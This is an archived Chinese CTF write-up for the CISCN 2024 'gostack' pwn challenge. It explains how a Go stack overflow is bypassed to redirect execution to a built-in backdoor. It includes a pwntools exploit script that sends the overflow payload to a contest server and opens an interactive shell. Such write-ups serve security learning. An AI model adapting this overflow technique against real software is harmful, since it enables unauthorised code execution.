---
title: ciscn2024 - gostack
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/05/22/gostack
published_at: '2024-05-22'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- ROP
- go
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:ff91ab9787ec3494a309864c674666b52b4eea3c0c5afefee1c229d2e4b52029
---

> **原文标题**：ciscn2024 - gostack
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/05/22/gostack>
> **发布日期**：2024-05-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Partial |
| Canary | off |
| NX | on |
| PIE | off |
| strip | yes |
| go | 1.18.1 |

## 解题思路

一道简单的go的栈溢出题

经测试，发现输入0x100个字符后就会报错非法内存访问，调试器跟一下，
发现原来`rbp - 0xc8`的位置上是一个go指针，随便填一个合法地址继续溢出写，
会报什么超出限制，发现`rbp - 0xc0`的位置上是一个较小的值，填0后继续溢出写，
就可以成功控制返回地址了

实际上错误都是由`Fprintf`引发的，第一次解引用了错误的地址，第二次覆盖了一个过大的`len`，
如图所示

![bypass](./images/01.webp)

网上很多wp写rop的链子，很怪，程序不是提供了后门吗。。直接把返回地址修改成`&main.main.func2`，
就可以任意执行一个shell命令，输入`cat flag`就可以获得flag

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './gostack'

def payload(lo:int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh, 'b *0x4a09d8\nb *0x4a0a88\nc')
    else:
        sh = remote('8.147.132.179', 39522)
    backdoor = 0x4a05a0

    sh.sendline(b'0'*0x100 + p64(0xc000012040) + p64(0) + b'0'*0xc0 +
                p64(backdoor))

    sh.interactive()
```

![success](./images/02.webp)
